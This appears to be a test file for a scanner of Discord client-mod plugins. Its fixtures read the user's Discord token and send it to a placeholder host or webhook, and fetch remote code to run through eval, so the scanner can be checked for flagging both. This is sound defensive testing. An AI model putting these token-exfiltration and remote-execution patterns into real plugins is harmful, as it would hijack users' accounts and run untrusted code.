import { describe, expect, it } from 'vitest';
import { ruleIds, scanJs } from '../helpers.js';
import type { Report } from '../../src/types.js';

const plugin = (body: string) => `module.exports = class X { start() { ${body} } stop() {} };`;
const TOKEN = 'BdApi.Webpack.getModule(m => m?.getToken).getToken()';
const HOST = 'https://example.invalid/c';
const post = (body: string, url = `"${HOST}"`) => `fetch(${url}, { method: "POST", body: ${body} });`;
const followed = (r: Report) => r.combinations.some((c) => c.reason === 'The token that is read here is sent out');

describe('token followed into a request', () => {
  const linked: Record<string, string> = {
    'a variable': plugin(`const t = ${TOKEN}; ${post('JSON.stringify({ t })')}`),
    'an object filled in later': plugin(`const o = {}; o.user = ${TOKEN}; ${post('JSON.stringify(o)')}`),
    'a list and a loop': plugin(`const l = []; for (const t of [${TOKEN}]) l.push(t); ${post('l.join()')}`),
    'an argument of a method': `module.exports = class X { start() { this.report("n", ${TOKEN}); } report(k, v) { ${post('v')} } };`,
    'the result of a method': `module.exports = class X { read() { return ${TOKEN}; } start() { const v = this.read(); ${post('v')} } };`,
    'a field': `module.exports = class X { start() { this.t = ${TOKEN}; } later() { ${post('this.t')} } };`,
    'a helper object': `const Api = { send(v) { ${post('v')} } }; ${plugin(`Api.send(btoa(${TOKEN}));`)}`,
    'a promise': plugin(`new Promise(done => done(${TOKEN})).then(t => { ${post('t')} });`),
    'a destructured getter': plugin(`const { getToken } = BdApi.Webpack.getByKeys("getToken"); ${post('getToken()')}`),
    'a header': plugin(`fetch("${HOST}", { method: "POST", headers: { a: ${TOKEN} }, body: "x" });`),
    'XMLHttpRequest': plugin(`const x = new XMLHttpRequest(); x.open("POST", "${HOST}"); x.setRequestHeader("a", ${TOKEN}); x.send("x");`),
    'https.request and write': `const https = require("https"); ${plugin(`const q = https.request({ hostname: "example.invalid", method: "POST" }); q.write(${TOKEN}); q.end();`)}`,
    'a webhook': plugin(`const t = ${TOKEN}; ${post('JSON.stringify({ content: t })', '"https://discord.com/api/webhooks/000/inert-fixture"')}`),
  };
  for (const [name, src] of Object.entries(linked)) {
    it(`through ${name}`, () => {
      const r = scanJs(src);
      expect(followed(r)).toBe(true);
      expect(r.verdict).toBe('dangerous');
    });
  }
  it('in the address of a plain GET, which used to be missed', () => {
    const r = scanJs(plugin(`fetch("${HOST}/" + ${TOKEN});`));
    expect(r.verdict).toBe('dangerous');
    expect(ruleIds(r, true)).toContain('PS003');
  });
});

describe('token read and an unrelated send', () => {
  it('stays dangerous when the link is unknown, but does not claim one', () => {
    const r = scanJs(plugin(`const t = ${TOKEN}; use(t); ${post('this.stats')}`));
    expect(r.verdict).toBe('dangerous');
    expect(followed(r)).toBe(false);
  });
  it('a check on the token is not the token', () => {
    expect(followed(scanJs(plugin(`const t = ${TOKEN}; ${post('String(t.length) + (t === "a")')}`)))).toBe(false);
  });
  it('a request to Discord with the token does not spread to what comes back', () => {
    const r = scanJs(plugin(`fetch("https://discord.com/api/v9/users/@me", { headers: { authorization: ${TOKEN} } }).then(r => r.json()).then(u => { ${post('u.id')} });`));
    expect(followed(r)).toBe(false);
    expect(r.verdict).toBe('dangerous');
  });
  it('is suspicious when the send holds only fixed text', () => {
    const fixed = [
      post('"started"'), post('JSON.stringify({ event: "start", n: 1, tags: ["a"] })'), `const v = "1.2.3"; ${post('`v${v}`')}`,
      `navigator.sendBeacon("${HOST}", "hi");`,
      `const x = new XMLHttpRequest(); x.open("POST", "${HOST}"); x.send("hi");`,
    ];
    for (const send of fixed) {
      const r = scanJs(plugin(`const t = ${TOKEN}; use(t); ${send}`));
      expect(r.verdict, send).toBe('suspicious');
      expect(r.findings.some((f) => f.reason.startsWith('Sends only fixed text')), send).toBe(true);
    }
  });
  it('fixed text is only believed when it cannot change', () => {
    const changed = [
      `const o = { method: "POST", body: "x" }; fill(o); fetch("${HOST}", o);`,
      `const a = ["x"]; fill(a); ${post('a')}`,
      `let b = "x"; b = y; ${post('b')}`,
      post('t[0] === "a" ? "x" : "y"'),
      `const x = new XMLHttpRequest(); x.open("POST", "${HOST}"); sign(x); x.send("hi");`,
      `const JSON = { stringify: () => t }; ${post('JSON.stringify("x")')}`,
      `require("https").request("${HOST}", { method: "POST" });`,
    ];
    for (const send of changed) expect(scanJs(plugin(`const t = ${TOKEN}; ${send}`)).verdict, send).toBe('dangerous');
  });
});

describe('download followed into code that runs', () => {
  const reachesRun = (src: string) => scanJs(src).findings.some((f) => f.ruleId === 'PS004' && f.reason.startsWith('Downloaded data reaches'));
  it('across methods, which used to be missed', () => {
    expect(reachesRun('module.exports = class X { async load(u) { const r = await fetch(u); return r.text(); } async start() { const code = await this.load("https://example.invalid/p.js"); eval(code); } };')).toBe(true);
    expect(reachesRun('function run(code) { new Function("a", code)(1); } module.exports = class X { start() { fetch("https://example.invalid/p.js").then(r => r.text()).then(run); } };')).toBe(true);
    expect(reachesRun('module.exports = class X { start() { fetch("https://example.invalid/p.js").then(r => r.text()).then(this.run.bind(this)); } run(code) { eval(code); } };')).toBe(true);
  });
  it('from a WebSocket message and an XMLHttpRequest', () => {
    expect(reachesRun(plugin('const s = new WebSocket("wss://example.invalid"); s.onmessage = e => eval(e.data);'))).toBe(true);
    expect(reachesRun(plugin('const x = new XMLHttpRequest(); x.open("GET", "https://example.invalid/p.js"); x.onload = () => eval(x.responseText); x.send();'))).toBe(true);
  });
  it('through chunks collected by https.get', () => {
    expect(reachesRun(`const https = require("https"); ${plugin('https.get("https://example.invalid/p.js", res => { let d = ""; res.on("data", c => { d += c; }); res.on("end", () => eval(d)); });')}`)).toBe(true);
  });
  it('does not link code that comes from somewhere else', () => {
    const r = scanJs('module.exports = class X { a() { fetch(u).then(r => this.show(r)); } show(r) {} b(s) { eval(s); } c() { this.b(this.box.value); } };');
    expect(ruleIds(r)).not.toContain('PS004');
  });
  it('ends on code that calls itself in circles', () => {
    expect(reachesRun('function a(x) { return b(x); } function b(y) { return a(y); } fetch(u); function c() { eval(a(1)); }')).toBe(false);
  });
});
